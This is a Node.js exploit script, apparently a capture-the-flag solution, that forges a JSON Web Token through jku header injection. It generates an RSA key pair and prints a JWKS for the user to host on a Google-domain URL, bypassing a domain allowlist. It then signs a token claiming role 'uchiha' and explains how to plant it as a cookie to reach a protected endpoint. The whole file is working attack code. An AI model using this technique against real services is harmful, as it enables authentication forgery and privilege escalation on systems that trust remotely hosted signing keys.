import { generateKeyPair, exportJWK, SignJWT } from "jose";
import fs from "fs";

async function solve() {
  console.log("[*] Generating RSA Key Pair...");
  const { publicKey, privateKey } = await generateKeyPair("RS256");
  const publicJwk = await exportJWK(publicKey);
  publicJwk.use = "sig";
  publicJwk.alg = "RS256";
  publicJwk.kid = "attacker-key";

  const jwksPayload = { keys: [publicJwk] };
  console.log("\n[1] Copy the following JWKS JSON and host it on a service ending in .google.com");
  console.log("    (e.g., as a direct download link on Google Drive, or Google Apps Script)");
  console.log("=========================================================");
  console.log(JSON.stringify(jwksPayload, null, 2));
  console.log("=========================================================\n");

  const jkuUrl = process.argv[2] || "https://script.google.com/macros/s/AKfyc.../exec"; // Dummy default
  console.log(`[2] Using JKU URL: ${jkuUrl}`);
  console.log("    Run: node solve.js <YOUR_GOOGLE_URL> to inject your real URL.\n");

  console.log("[*] Forging JWT with role='uchiha'...");
  const token = await new SignJWT({ sub: "attacker", role: "uchiha" })
    .setProtectedHeader({ alg: "RS256", kid: "attacker-key", jku: jkuUrl })
    .setIssuedAt()
    .setExpirationTime("2h")
    .sign(privateKey);

  console.log("\n[3] Your Malicious JWT:");
  console.log("=========================================================");
  console.log(token);
  console.log("=========================================================\n");
  console.log("[4] Usage:");
  console.log("    Set this token as the `token` cookie in your browser and visit /power to get the flag!");
}

solve().catch(console.error);